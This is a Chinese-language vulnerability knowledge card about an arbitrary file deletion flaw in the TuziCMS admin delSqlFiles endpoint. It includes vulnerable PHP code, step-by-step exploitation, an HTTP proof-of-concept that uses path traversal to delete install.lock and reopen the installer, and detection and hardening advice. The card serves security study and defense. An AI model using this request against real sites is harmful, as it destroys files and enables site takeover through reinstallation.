---
id: web-generic-file-inclusion-tuzicms-database-delsqlfiles-unlink
title: TuziCMS 后台 delSqlFiles 把 sqlfilename 拼进 unlink 路径：任意文件删除可删 install.lock 等
type: scenario
domain: web
path: web/generic/file-inclusion
technique: tuzicms-delsqlfiles-unlink-path-concat
aliases:
- TuziCMS 任意文件删除
- delSqlFiles 删除任意文件
- sqlfilename 路径拼接 unlink
tags:
- php
- thinkphp
- cms
- arbitrary-file-delete
- unlink
- path-traversal
- backend
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T04:52:44+08:00'
  notes: 已对照原文与图15-16核对：I('sqlfilename')/I('key') 直拼 getDbPath().'/'.file 后 unlink、POST sqlfilename=./s.txt 请求与原文一致；index.php 安装检测（图22）支持删 install.lock 触发重装链。medium 保留：原文未展示删除成功结果截图、未验证 ../ 实际删除；dedup top 为 lmxcms 等同类删除卡（0.862），非同链
---

## 一句话结论

TuziCMS 后台 `Manage/Database/delSqlFiles` 把用户提交的 `sqlfilename`（或批量 `key[]`）直接拼到 `getDbPath().'/'` 后面交给 `unlink()`，没有任何路径规范化或 `..` 过滤；登录后台后即可用 `../` 穿越删除数据库备份目录之外的任意可写/可删文件，例如安装锁 `Install/install.lock`（删除后可触发重装流程）。

## 原理

- **代码**：`App/Manage/Controller/DatabaseController.class.php` 中：
  ```php
  $batchFlag = I('get.batchFlag', 0, 'intval');
  if ($batchFlag) {
      $files = I('key', array());
  } else {
      $files[] = I('sqlfilename', '');
  }
  if (empty($files)) { $this->error('请选择要删除的sql文件'); }
  foreach ($files as $file) {
      unlink($this->getDbPath() . '/' . $file);
  }
  ```
  `$file` 完全来自请求，仅被拼接到备份目录前缀之后，没有 `basename()`、`realpath()` 或白名单校验。
- **穿越**：`sqlfilename=../其他目录/文件名` 或 `../../` 即可跳出备份目录；文件是否可删取决于 Web 进程对目标路径的写权限。
- **典型危害**：删除 `Install/install.lock` 会使 TuziCMS 的安装检测（`index.php` 中 `file_exists('./Install/') && !file_exists('./Install/install.lock')` 时跳转安装页）重新生效，从而打开重装/数据库重置入口；也可删除应用配置、日志、其他站点文件造成破坏。
- **权限**：Database 模块属于后台，需要管理员会话。原文以 `sqlfilename=./s.txt` 演示删除备份目录内文件。

## 触发条件

- 目标为 TuziCMS，后台 Database 删除接口可访问（管理员会话）。
- Web 进程对目标文件所在目录有写权限（删除文件需要目录可写）。
- 知道或能列出目标文件相对 `getDbPath()` 的路径。

## 利用步骤

1. 登录后台，进入数据库管理/备份页面，获取 `delSqlFiles` 路由与参数名。
2. 单文件删除：`POST /index.php/Manage/Database/delSqlFiles`，`sqlfilename=./s.txt` 验证接口。
3. 路径穿越：`sqlfilename=../../Install/install.lock`（按实际层级调整）删除安装锁。
4. 访问站点确认重装入口出现，进一步走安装流程；或删除其他目标文件。

## PoC

```http
POST /tuzicms-master/index.php/Manage/Database/delSqlFiles HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>
Content-Type: application/x-www-form-urlencoded

sqlfilename=../../Install/install.lock
```

## 变体与关联

- 同类后台拼接删除卡：[[web-generic-file-inclusion-jfinalcms-database-delete-backup-name-traversal]]、[[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]。
- 删除安装锁后重装 getshell 的通用套路与 [[web-generic-file-inclusion-clearcache-array-item-traversal-deldir]] 一类的删除原语互补。
- ThinkPHP 3.2 后台的 `I()` 默认过滤器不处理 `../`，路径参数必须自行校验。

## 检测与防御

- `unlink` 前用 `basename()` 取文件名并限定删除目录，`realpath()` 校验目标仍在备份目录内。
- 备份目录与 `Install/` 目录分离，`install.lock` 放 Web 根外或设为不可删。
- 检测：后台请求参数含 `../`、`..\`；备份目录删除接口访问非 `.sql` 文件名；`install.lock` 丢失告警。
